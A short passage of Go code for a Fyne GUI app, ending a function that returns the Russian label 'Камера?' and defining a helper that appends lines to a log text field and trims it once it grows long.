        return "Камера?"
    }
}
func appendLog(entry *widget.Entry, text string) {
	fyne.Do(func() {
		current := entry.Text
		if len(current) > 4000 {
			current = current[len(current)-3000:]
		}
		if current == "" {
			entry.SetText(text)
		} else {
			entry.SetText(current + "\n" + text)
		}
	})
}
